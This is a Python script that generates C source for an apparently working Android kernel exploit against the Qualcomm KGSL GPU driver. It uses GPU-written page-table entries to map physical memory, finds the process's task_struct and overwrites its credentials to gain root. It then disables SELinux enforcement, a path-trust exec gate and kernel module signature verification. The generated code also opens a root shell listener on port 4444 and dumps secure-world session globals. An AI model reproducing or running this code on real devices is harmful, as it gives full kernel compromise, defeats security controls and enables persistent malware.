#!/usr/bin/env python3
# Generate tools/kgsl-a64-rootscan.c from tools/kgsl-a64-kread3.c:
#  - inserts gw_window() (one GPU submit fills all 512 PTEs of the reclaimed page)
#  - replaces the old [6] probe with a physical task_struct finder + init_cred write
# Usage: python3 -I tools/gen_rootscan.py <src.c> <dst.c>
import sys

s = open(sys.argv[1]).read()

helper = '''static void gw_window(uint64_t gpage, uint64_t B, uint32_t attr, uint32_t hi,
                      int zero, uint32_t mval){
    mark[0]=0; uint32_t *p=cmd; memset(cmd,0,0x10000);
    for(int e=0;e<512;e++){
        uint32_t lo, hv;
        if(zero){ lo=0; hv=0; }
        else { uint64_t pa64=B+(uint64_t)e*0x1000u;
               lo=(uint32_t)(pa64&0xFFFFF000u)|attr;
               /* hi[15:0] are OA[47:32]: REPLACE them; PXN/UXN/DIRTY live
                  in hi[23:21] and must be preserved */
               hv=(hi&0xFFFF0000u)|(uint32_t)((pa64>>32)&0xFFFFu); }
        *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,gpage+(uint64_t)e*8u); *p++=lo;
        *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,gpage+(uint64_t)e*8u+4u); *p++=hv;
    }
    *p++=t7(CP_EVENT_WRITE,4); *p++=0x1Cu; p=put_addr(p,mgpu); *p++=0u;
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,mgpu); *p++=mval;
    submit((unsigned)(p-cmd),mval);
}
'''
i = s.index('int main(void){')
s = s[:i] + helper + s[i:]

# Many children share our comm: the physical scan is far more likely to find a
# task_struct with a known pid, and whichever child gets its cred switched
# reports root itself.
kids_helper = '''static int pid_known(uint32_t p, uint32_t me, pid_t *kids, int nk){
    if(p == me) return 1;
    for(int i=0;i<nk;i++) if(p == (uint32_t)kids[i]) return 1;
    return 0;
}
'''
kids_block = r'''    static pid_t kids[200]; int nk=0;
    for(int i=0;i<200;i++){
        pid_t p=fork();
        if(p==0){
            for(;;){
                if(getuid()==0){
                    { char eb[4]; memset(eb,0,sizeof eb);
                      int ef=open("/sys/fs/selinux/enforce",O_RDONLY);
                      if(ef>=0){ ssize_t z=read(ef,eb,1); (void)z; close(ef); }
                      if(eb[0]!='0'){ struct timespec tw={0,100000000}; nanosleep(&tw,NULL); continue; } }
                    { int ef=open("/sys/fs/selinux/enforce",O_WRONLY);
                      if(ef>=0){ ssize_t z=write(ef,"0",1); (void)z; close(ef); } }
                    { int af=open("/proc/self/attr/current",O_WRONLY);
                      if(af>=0){ ssize_t z=write(af,"u:r:shell:s0",13); (void)z; close(af); } }
                    printf("[R] child %d got uid 0\n",getpid()); fflush(0);
                    static int demo=0;
                    const char *pf[]={"/data/local/tmp/root_proof",
                                      "/sdcard/root_proof.txt",
                                      "/data/root_proof"};
                    for(int pi=0;pi<3;pi++){
                        int f=open(pf[pi],O_WRONLY|O_CREAT|O_TRUNC,0644);
                        if(f>=0){ char b[160];
                            int n=snprintf(b,sizeof b,
                                "ROOT pid=%d uid=%d euid=%d gid=%d\n",
                                getpid(),getuid(),geteuid(),getgid());
                            if(n>0){ ssize_t z=write(f,b,n); (void)z; } close(f); }
                    }
                    if(!demo){
                        demo=1;
                        /* HARET: shell server first - nothing (BIDE ioctls, forks) can block it */
                        {
                            pid_t hsp=fork();
                            if(hsp==0){
                                                int ls=socket(AF_INET,SOCK_STREAM,0);
                                                struct sockaddr_in sa; memset(&sa,0,sizeof sa);
                                                sa.sin_family=AF_INET; sa.sin_port=htons(4444);
                                                sa.sin_addr.s_addr=htonl(0x7f000001);
                                                if(ls>=0 && bind(ls,(struct sockaddr*)&sa,sizeof sa)==0 &&
                                                   listen(ls,4)==0){
                                                    setsid();
                                                    printf("[S] root shell 127.0.0.1:4444\n"); fflush(0);
                                                    for(;;){
                                                        int cs=accept(ls,0,0);
                                                        if(cs<0){ struct timespec tw={0,100000000};
                                                                  nanosleep(&tw,NULL); continue; }
                                                        if(fork()==0){
                                                            dup2(cs,0); dup2(cs,1); dup2(cs,2); close(cs);
                                                            execl("/system/bin/sh","sh",(char*)0);
                                                            _exit(127);
                                                        }
                                                        close(cs);
                                                    }
                                                }
                        
                                _exit(0);
                            }
                        }
                        { int bf=open("/dev/null",O_RDWR);
                          if(bf>=0){
                              int myp=(int)getpid();
                              long r107=ioctl(bf,107,(unsigned long)&myp);
                              long r110=ioctl(bf,110,(unsigned long)&myp);
                              long r120=ioctl(bf,120,(unsigned long)&myp);
                              printf("[BIDE] open ok 107=%ld 110=%ld 120=%ld\n",r107,r110,r120);
                              struct { int32_t pid; uint32_t firstboot; uint8_t nonce[64]; uint64_t counter; } fb;
                              memset(&fb,0,sizeof fb);
                              fb.pid=(int32_t)myp;
                              long r114=ioctl(bf,114,(unsigned long)&fb);
                              printf("[BIDE] firstboot rc=%ld fb=%u\n",r114,(unsigned)fb.firstboot);
                              if(r114==0 && fb.firstboot==0){
                                  char hx[160]; int hp=0;
                                  for(int k=0;k<64 && hp<(int)sizeof(hx)-3;k++)
                                      hp+=snprintf(hx+hp,sizeof(hx)-hp,"%02x",fb.nonce[k]);
                                  hx[hp]=0;
                                  printf("[BIDE] nonce=%s cnt=%llu\n",hx,(unsigned long long)fb.counter);
                              }
                              close(bf);
                          } else printf("[BIDE] open failed errno=%d\n",errno);
                        }
                        pid_t ip=fork();
                        if(ip==0){
                            execl("/system/bin/sh","sh","-c",
                                  "id > /data/local/tmp/root_id.txt 2>&1; "
                                  "cat /proc/self/status >> /data/local/tmp/root_id.txt; "
                                  "cp /data/local/tmp/root_id.txt /sdcard/root_id.txt 2>/dev/null",
                                  (char*)0);
                            _exit(127);
                        }
                    }
                }
                struct timespec ts={0,300000000}; nanosleep(&ts,NULL);
            }
            _exit(0);
        }
        if(p<0) break;
        kids[nk++]=(pid_t)p;
    }
    printf("[K] kids=%d\\n",nk); fflush(0);
'''
s = s.replace('int main(void){', kids_helper + 'int main(void){\n' + kids_block, 1)

s = s.replace('if(*(volatile uint32_t*)(w+bo+0x3c8u)!=mypid) continue;',
              'if(!pid_known(*(volatile uint32_t*)(w+bo+0x3c8u),mypid,kids,nk)) continue;', 1)
s = s.replace('if(pidv==mypid && cc>=0){',
              'if(pid_known(pidv,mypid,kids,nk) && cc>=0){', 1)
s = s.replace('if(pidv==mypid && live){',
              'if(pid_known(pidv,mypid,kids,nk) && live){', 1)

a_anchor = '    int ec=-1; for(int e=0;e<512;e++){ if(pg[e*2]==0 && pg[e*2+1]==0){ ec=e; break; } }'
b_anchor = '    park_forever("kernel read test done");'
a = s.index(a_anchor)
b = s.index(b_anchor)

block = '''    /* ---- window self-check: map the window containing our own known magic
       page and verify the content through the bulk-filled PTEs ---- */
    { unsigned long aPA=alo&0xFFFFF000u;
      uint32_t B2=(uint32_t)(aPA&0xFFE00000u);
      uint32_t idx=(uint32_t)((aPA-B2)>>12);
      gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x6000u+((B2>>21)&0x7Fu));
      SETTLE();
      uint32_t got=*(volatile uint32_t*)(rb+(unsigned long)idx*0x1000);
      printf("[9] window-check B=%08x idx=%u expect=%08x got=%08x %s\\n",
             B2,idx,ma,got,(got==ma)?"OK":"FAIL");
      gw_window(gpage,0,0,0,1,0x6800u+((B2>>21)&0x7Fu));
      SETTLE();
      if(got!=ma){ printf("[9] window mapping broken; parking\\n");
                   park_forever("window mapping broken"); }
    }
    /* ---- physical task_struct finder + init_cred escalation ---- */
    static const uint64_t INIT_CRED = 0xffffffc0014e6490ULL;
    uint32_t startB=0x48800000u, endB=0x4cc00000u;
    { const char *e=getenv("START"); if(e) startB=(uint32_t)strtoul(e,0,0);
      e=getenv("END"); if(e) endB=(uint32_t)strtoul(e,0,0); }
    uint32_t mypid=getpid();
    uint32_t taskPA=0, winB=0; uint64_t credv=0;
    printf("[8] scan %08x-%08x pid=%u\\n",startB,endB,mypid);
    for(uint32_t B=startB; B<endB && !taskPA; B+=0x200000u){
        printf("[8w] %08x\\n",B); fflush(0);
        gw_window(gpage,B,alo&0xFFFu,ahi,0,0x4000u+((B>>21)&0x7Fu));
        /* force a TLB flush for the region: the scan reuses the same VAs for
           every window, so without this the CPU keeps stale translations */
        mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
        mprotect((void*)rb, RSTRIDE, PROT_READ);
        SETTLE();
        volatile unsigned char *w=(volatile unsigned char*)rb;
        int kv=0, cp=0;
        for(uint32_t o=0;o<0x200000u-0x1000u;o+=8u){
            uint64_t v=*(volatile uint64_t*)(w+o);
            if(v<0xffffffc000000000ULL||v>=0xffffffc200000000ULL) continue;
            kv++;
            uint64_t v2=*(volatile uint64_t*)(w+o+0xb8u);
            if(v2<0xffffffc000000000ULL||v2>=0xffffffc200000000ULL) continue;
            cp++;
            if(o<0xa00u) continue;
            uint32_t bo=o-0xa00u;
            if(bo+0xac0u>0x200000u) continue;
            if(*(volatile uint32_t*)(w+bo+0x3c8u)!=mypid) continue;
            taskPA=B+bo; winB=B; credv=v;
            printf("[8] TASK pa=%08x cred=%016llx pid=%u\\n",
                   taskPA,(unsigned long long)v,mypid);
            break;
        }
        printf("[8k] %08x kv=%d cp=%d\\n",B,kv,cp); fflush(0);

        /* comm locator: scan ALL occurrences in the window; page-cache copies
           of the binary name come first, real task_structs may be later */
        for(uint32_t c=0;c+8u<0x200000u && !taskPA;c++){
            if(!(w[c]=='k'&&w[c+1]=='g'&&w[c+2]=='s'&&w[c+3]=='l'&&
                 w[c+4]=='-'&&w[c+5]=='a'&&w[c+6]=='6'&&w[c+7]=='4')) continue;
            printf("[8c] %08x comm@%x\\n",B,c); fflush(0);
            /* the comm field sits at a FIXED offset 0xf48 inside task_struct
               (learned from a pid-validated candidate); require it exactly,
               otherwise every page-cache copy of the name is a false hit */
            if(c<0x568u) continue;
            uint32_t bo=c-0x568u;
            if(bo+0xac0u>0x200000u) continue;
            uint64_t v=*(volatile uint64_t*)(w+bo+0xa00u);
            uint64_t v2=*(volatile uint64_t*)(w+bo+0xab8u);
            if(v<0xffffffc000000000ULL||v>=0xffffffc200000000ULL) continue;
            if(v2<0xffffffc000000000ULL||v2>=0xffffffc200000000ULL) continue;
            if(!pid_known(*(volatile uint32_t*)(w+bo+0x3c8u),mypid,kids,nk)) continue;
            taskPA=B+bo; winB=B; credv=v;
            printf("[8] TASK(comm@568) pa=%08x cred=%016llx\\n",
                   taskPA,(unsigned long long)v);
        }
    }
    if(!taskPA){ gw_window(gpage,0,0,0,1,0x4C00u); SETTLE();
                 printf("[8] task not found in range\\n"); }
    else {
        volatile unsigned char *w=(volatile unsigned char*)rb;
        uint32_t bo=taskPA-winB;
        mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
        uint32_t pidv=*(volatile uint32_t*)(w+bo+0x3c8u);
        printf("[8] pid_at_base=%u want=%u\\n",pidv,mypid);
        /* LIVENESS: a freed task_struct of an old process with the same pid/comm
           survives in slab pages. Overwrite 4 comm bytes and read /proc/self/comm:
           only the live task changes its name. */
        int live=0;
        int cc=(int)(bo+0x568u);
        if((uint32_t)cc+8u>=0x200000u) cc=-1;
        if(pid_known(pidv,mypid,kids,nk) && cc>=0){
            w[cc]='z'; w[cc+1]='z'; w[cc+2]='z'; w[cc+3]='z';
            char cb[32]; char cpath[64]; memset(cb,0,sizeof cb);
            snprintf(cpath,sizeof cpath,"/proc/%u/comm",pidv);
            int cf=open(cpath,O_RDONLY);
            if(cf>=0){ ssize_t z=read(cf,cb,31); (void)z; close(cf); }
            live=(cb[0]=='z'&&cb[1]=='z'&&cb[2]=='z'&&cb[3]=='z');
            printf("[8] commtest pid=%u [%s] live=%d\\n",pidv,cb,live);
        }
        int attempted=0, patchok=0;
        uint32_t g_mstart=0;
        if(pid_known(pidv,mypid,kids,nk) && live){
            /* SID-preserving escalation: patch the found task cred in place.
               uid family -> 0, caps -> ones; SELinux context untouched.
               fork() copies the cred, so the target (usually a child) itself
               becomes uid 0 and its proof loop fires. */
            uint64_t credv=*(volatile uint64_t*)(w+bo+0xa00u);
            printf("[C] live pid=%u credva=%016llx\\n",pidv,(unsigned long long)credv);
            /* Self-calibrate the direct-map offset: empty list_heads inside a
               task_struct point at themselves, so qword@o == PAGE_OFFSET+base+o.
               base VA minus the known physical PA gives memstart_addr. */
            uint32_t cand[32]; int cnt[32]; int nc=0;
            for(uint32_t o=0;o<0xab0u;o+=8u){
                uint64_t v=*(volatile uint64_t*)(w+bo+o);
                uint64_t v2=*(volatile uint64_t*)(w+bo+o+8u);
                if(v!=v2) continue;   /* empty list_head: next==prev==self */
                if(v<0xffffffc000000000ULL||v>=0xffffffc200000000ULL) continue;
                uint32_t c=(uint32_t)(v-0xffffffc000000000ULL-o);
                int f=-1;
                for(int k=0;k<nc;k++) if(cand[k]==c){ f=k; break; }
                if(f<0 && nc<32){ cand[nc]=c; cnt[nc]=0; f=nc++; }
                if(f>=0) cnt[f]++;
            }
            uint32_t mstart=0x10000000u; int best=0;
            for(int k=0;k<nc;k++)
                if(cnt[k]>=3 && cnt[k]>best && cand[k]<=taskPA){
                    best=cnt[k]; mstart=taskPA-cand[k];
                }
            printf("[C] mstart=%08x base_hits=%d\\n",mstart,best);
            g_mstart=mstart;
            uint64_t vaoff=credv-0xffffffc000000000ULL;
            uint32_t ms[4]; int nms=0;
            ms[nms++]=mstart;
            { const uint32_t alt[3]={0x10000000u,0u,0x40000000u};
              for(int a=0;a<3;a++){
                  int dup=0;
                  for(int k=0;k<nms;k++) if(ms[k]==alt[a]) dup=1;
                  if(!dup && nms<4) ms[nms++]=alt[a];
              } }
            int rooted=0;
            for(int t=0;t<nms && !rooted;t++){
                uint64_t pa=vaoff+(uint64_t)ms[t];
                uint64_t B2=pa&~0x1FFFFFULL;
                uint32_t off=(uint32_t)(pa-B2);
                printf("[C] map pa=%08llx ms=%08x\\n",
                       (unsigned long long)pa,ms[t]);
                if(off+0x80u>0x200000u) continue;
                /* evict dirty CPU lines of the PTE page BEFORE the GPU rewrites
                   it, else a later mprotect writes stale PTEs back and every
                   candidate keeps reading the first window */
                SETTLE();
                gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x6200u+(uint32_t)t);
                /* real RO->RW transition: change_pte_range walks the fresh GPU
                   entries and pte_mkwrite()s them; VMA stays RW for the stores */
                mprotect((void*)rb, RSTRIDE, PROT_READ);
                mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
                SETTLE();
                volatile uint32_t *cp=(volatile uint32_t*)((volatile unsigned char*)rb+off);
                uint32_t usage=cp[0];
                printf("[C] try pa=%08llx off=%x usage=%u w1=%u w2=%u\\n",
                       (unsigned long long)pa,off,usage,cp[1],cp[2]);
                /* locate 8 consecutive uid/gid words all equal to 2000 (shell).
                   Layout-proof: cred->usage may be atomic_t (4 bytes) or
                   atomic_long_t (8 bytes) and CONFIG_DEBUG_CREDENTIALS inserts
                   fields before uid. */
                int ui=-1;
                for(int i=1;i<=12 && ui<0;i++){
                    if(cp[i]!=2000u) continue;
                    int ok=1;
                    for(int j=1;j<8;j++) if(cp[i+j]!=2000u){ ok=0; break; }
                    if(ok) ui=i;
                }
                /* fork() COPIES the cred (copy_creds -> prepare_creds: memcpy,
                   usage=1 -> 2), so a child cred has usage ~2. Require only a
                   live cred: freed creds have usage 0. */
                if(ui<0 || usage<1u || usage>0x10000u) continue;
                printf("[C] cred ids ui=%d: %u %u %u %u %u %u %u %u\\n",ui,
                       cp[ui],cp[ui+1],cp[ui+2],cp[ui+3],
                       cp[ui+4],cp[ui+5],cp[ui+6],cp[ui+7]);
                /* uid family -> 0, keep GID family 2000: group access to the
                   0771 /data/local/tmp short-circuits in_group_p */
                cp[ui+0]=0; cp[ui+2]=0; cp[ui+4]=0; cp[ui+6]=0;
                /* first four cap sets (inh/permitted/effective/bset); safe even
                   when this cred has no cap_ambient, ambient stays 0 */
                for(int k=9;k<=16;k++) cp[ui+k]=0xffffffffu;
                SETTLE();
                int ok=(cp[ui]==0u && cp[ui+4]==0u && cp[ui+9]==0xffffffffu);
                printf("[C] patched uid=%u euid=%u fsgid=%u parent_uid=%d ok=%d\\n",
                       cp[ui],cp[ui+4],cp[ui+7],getuid(),ok);
                if(ok){
                    rooted=1;
                    if(pidv==mypid && getuid()==0){
                        int f=open("/data/local/tmp/root_proof",O_WRONLY|O_CREAT|O_TRUNC,0644);
                        if(f>=0){ ssize_t z=write(f,"ROOT\\n",5); (void)z; close(f); }
                    }
                    printf("[C] ROOT achieved (in-place cred, pid=%u)\\n",pidv);
                }
            }
            attempted=1; patchok=rooted;
            if(!rooted) printf("[C] in-place patch failed\\n");
            live=0;  /* the window was remapped to the cred page; skip the old path */
        }
        if(pid_known(pidv,mypid,kids,nk) && live){
            /* diagnostics: the child's real uid before/after, and a raw dump of
               the task_struct so the true cred field can be identified offline */
            char st[256]; char spath[64];
            snprintf(spath,sizeof spath,"/proc/%u/status",pidv);
            memset(st,0,sizeof st);
            { int sf=open(spath,O_RDONLY); if(sf>=0){ ssize_t z=read(sf,st,255); (void)z; close(sf);} }
            { char *up=strstr(st,"Uid:"); if(up){ char *nl=strchr(up,'\n'); if(nl)*nl=0;
                  printf("[8] status-before %s\\n",up); } }
            if(bo+0xc10u<0x200000u){
                for(uint32_t q=0x3c0;q<0xc00;q+=16)
                    printf("[D] %03x: %016llx %016llx\\n",q,
                           (unsigned long long)*(volatile uint64_t*)(w+bo+q),
                           (unsigned long long)*(volatile uint64_t*)(w+bo+q+8));
            }
            volatile uint64_t *pr=(volatile uint64_t*)(w+bo+0xa00u);
            volatile uint64_t *pc=(volatile uint64_t*)(w+bo+0xab8u);
            printf("[8] before uid=%d cred=%016llx real=%016llx\\n",
                   getuid(),(unsigned long long)*pr,(unsigned long long)*pc);
            int wf=0;
            if(sigsetjmp(jb,1)==0){ *pr=INIT_CRED; *pc=INIT_CRED; }
            else { wf=1; printf("[8] WRITE FAULT sig=%d code=%d\\n",g_sig,g_code); }
            uint64_t chk=*pr, chk2=*pc;
            printf("[8] stored: cred=%016llx real=%016llx (want %016llx) %s\\n",
                   (unsigned long long)chk,(unsigned long long)chk2,
                   (unsigned long long)INIT_CRED,
                   (!wf&&chk==INIT_CRED&&chk2==INIT_CRED)?"WRITE-OK":"WRITE-FAIL");
            printf("[8] after uid=%d euid=%d\\n",getuid(),geteuid());
            memset(st,0,sizeof st);
            { int sf=open(spath,O_RDONLY); if(sf>=0){ ssize_t z=read(sf,st,255); (void)z; close(sf);} }
            { char *up=strstr(st,"Uid:"); if(up){ char *nl=strchr(up,'\n'); if(nl)*nl=0;
                  printf("[8] status-after %s\\n",up); } }
            { struct timespec ts2={0,500000000}; nanosleep(&ts2,NULL);
              memset(st,0,sizeof st);
              int sf2=open(spath,O_RDONLY);
              if(sf2>=0){ ssize_t z=read(sf2,st,255); (void)z; close(sf2); }
              { char *up2=strstr(st,"Uid:"); char *stt=strstr(st,"State:");
                if(up2){ char *nl=strchr(up2,10); if(nl)*nl=0;
                    printf("[8] status-late %s\\n",up2); }
                if(stt){ char *nl=strchr(stt,10); if(nl)*nl=0;
                    printf("[8] state-late %s\\n",stt); }
                else printf("[8] late: /proc/%u gone\\n",pidv); }
            }
            if(getuid()==0){
                int f=open("/data/local/tmp/root_proof",O_WRONLY|O_CREAT|O_TRUNC,0644);
                if(f>=0){ ssize_t z=write(f,"ROOT\\n",5); (void)z; close(f); }
                printf("[8] ROOT achieved\\n");
            }
            /* the escalated task is usually a CHILD: watch for its proof file */
            { int got=0;
              for(int w=0;w<30 && !got;w++){
                  struct timespec ts={0,100000000}; nanosleep(&ts,NULL);
                  int pf=open("/data/local/tmp/root_proof",O_RDONLY);
                  if(pf>=0){ close(pf); got=1; }
              }
              if(got) printf("[8] ROOT achieved (child proof)\\n");
            }
        } else {
            if(patchok) { /* root achieved above; nothing to report */ }
            else if(attempted) printf("[8] patch attempted; no root\\n");
            else { printf("[8] stale/mismatch -> no write\\n");
                   printf("[8] task not found in range\\n"); }
        }
        /* ---- push further: SELinux permissive through the same phys write.
           selinux_enforcing VA offset 0x1507200 (recovered vmlinux);
           PA = offset + memstart_addr (self-calibrated above).  Gate on
           reading 1 before writing, so a wrong symbol/offset is harmless. */
        if(g_mstart){
            uint64_t sv=(uint64_t)0x1507200u+(uint64_t)g_mstart;
            uint64_t B2=sv&~0x1FFFFFULL;
            uint32_t off=(uint32_t)(sv-B2);
            printf("[X] selinux phys=%08llx\\n",(unsigned long long)sv);
            SETTLE();
            gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x7000u);
            mprotect((void*)rb, RSTRIDE, PROT_READ);
            mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
            SETTLE();
            volatile uint32_t *sp=(volatile uint32_t*)((volatile unsigned char*)rb+off);
            uint32_t cur=*sp;
            printf("[X] selinux_enforcing=%u\\n",cur);
            if(cur==1u){
                *sp=0; SETTLE();
                printf("[X] selinux_enforcing now=%u (permissive)\\n",*sp);
            } else if(cur==0u){
                printf("[X] already permissive\\n");
            } else {
                printf("[X] unexpected value -> not writing\\n");
            }
            mprotect((void*)rb, RSTRIDE, PROT_READ);
        }
        /* ---- PathTrust: root exec from non-trusted mounts (/data, /dev) is
           blocked with EPERM by pathtrust_bprm_set_creds.  The gate is the
           global int pathtrust_enforce, VA offset 0x1508fc8 (ldr at
           pathtrust_bprm_set_creds+0x110: ffffffc001508000+0xfc8).  Zero it
           through the same physical window so the rooted shell can exec a
           probe from /data.  Gate on reading 1. */
        if(g_mstart){
            uint64_t pv=(uint64_t)0x1508fc8u+(uint64_t)g_mstart;
            uint64_t B2=pv&~0x1FFFFFULL;
            uint32_t off=(uint32_t)(pv-B2);
            printf("[P] pathtrust phys=%08llx\\n",(unsigned long long)pv);
            SETTLE();
            gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x7200u);
            mprotect((void*)rb, RSTRIDE, PROT_READ);
            mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
            SETTLE();
            volatile uint32_t *pp=(volatile uint32_t*)((volatile unsigned char*)rb+off);
            uint32_t cur=*pp;
            printf("[P] pathtrust_enforce=%u\\n",cur);
            if(cur==1u){
                *pp=0; SETTLE();
                printf("[P] pathtrust_enforce now=%u (root exec from /data)\\n",*pp);
            } else if(cur==0u){
                printf("[P] already disabled\\n");
            } else {
                printf("[P] unexpected value -> not writing\\n");
            }
            mprotect((void*)rb, RSTRIDE, PROT_READ);
        }
        /* ---- module signature gate: mod_verify_sig @ VA offset 0x124d30.
           Patch the prologue to mov w0,#0 ; ret so mod_verify_sig() returns
           success for any module, then churn caches so the instruction fetch
           sees the physically written code.  Gate on the original prologue
           (stp x29,x30,[sp,#-0xa0]! = 0xa9b67bfd) so a wrong address is a
           no-op read. */
        if(g_mstart){
            uint64_t mv=(uint64_t)0x124d30u+(uint64_t)g_mstart;
            uint64_t B2=mv&~0x1FFFFFULL;
            uint32_t off=(uint32_t)(mv-B2);
            printf("[M] mod_verify_sig phys=%08llx\\n",(unsigned long long)mv);
            SETTLE();
            gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x7400u);
            mprotect((void*)rb, RSTRIDE, PROT_READ);
            mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
            SETTLE();
            volatile uint32_t *mp=(volatile uint32_t*)((volatile unsigned char*)rb+off);
            printf("[M] prologue=%08x %08x\\n",mp[0],mp[1]);
            if(mp[0]==0xa9b67bfdu){
                mp[0]=0x52800000u; /* mov w0,#0 */
                mp[1]=0xd65f03c0u; /* ret */
                SETTLE();
                printf("[M] patched\\n");
                { size_t big=(48u<<20); unsigned char *p2=(unsigned char*)malloc(big);
                  if(p2){ for(size_t i=0;i<big;i+=64) p2[i]=(unsigned char)i;
                          for(size_t i=0;i<big;i+=64){ volatile unsigned char v=p2[i]; (void)v; }
                          free(p2); printf("[M] churn done\\n"); }
                  else printf("[M] churn malloc failed\\n"); }
            } else {
                printf("[M] unexpected prologue, not writing\\n");
            }
            mprotect((void*)rb, RSTRIDE, PROT_READ);
        }
        /* ---- dump candidate BIDE driver ctx globals (bide_tz.c).
           struct _tz_globals { handle; tz { nonce {session[64]; counter}; ... } }
           so ctx+0 is the qseecom handle and ctx+8..0x4f holds session+counter. */
        if(g_mstart){
            static const uint32_t CVA[9]={0x0162af18u,0x0197c6f0u,0x0197c720u,
                0x0197c880u,0x0197c8a0u,0x0197c998u,0x0197c9a0u,0x0197ca28u,0x0197ca50u};
            int df=open("/data/local/tmp/bide_ctx.bin",O_WRONLY|O_CREAT|O_TRUNC,0644);
            for(int i=0;i<9;i++){
                uint64_t v=(uint64_t)CVA[i]+(uint64_t)g_mstart;
                uint64_t B2=v&~0x1FFFFFULL;
                uint32_t off=(uint32_t)(v-B2);
                SETTLE();
                gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x7100u+(uint32_t)i);
                mprotect((void*)rb, RSTRIDE, PROT_READ);
                mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
                SETTLE();
                volatile unsigned char *bp=(volatile unsigned char*)rb+off;
                uint64_t q0=*(volatile uint64_t*)(bp);
                uint64_t cnt=*(volatile uint64_t*)(bp+0x48u);
                printf("[B] i=%d vaoff=%08x q0=%016llx cnt=%llu\\n",
                       i,CVA[i],(unsigned long long)q0,(unsigned long long)cnt);
                if(df>=0){
                    uint32_t hdr[2]={(uint32_t)i,CVA[i]};
                    ssize_t z=write(df,hdr,8); (void)z;
                    z=write(df,(const void*)bp,0x100); (void)z;
                }
            }
            if(df>=0) close(df);
            mprotect((void*)rb, RSTRIDE, PROT_READ);
        }
        mprotect((void*)rb, RSTRIDE, PROT_READ);
        gw_window(gpage,0,0,0,1,0x5000u);
        SETTLE();
        printf("[8] disarmed\\n");
    }
'''

block = block.replace("strchr(up,'"+chr(10)+"')", "strchr(up,10)")
s = s[:a] + block + s[b:]
open(sys.argv[2], 'w').write(s)
print("rootscan generated")
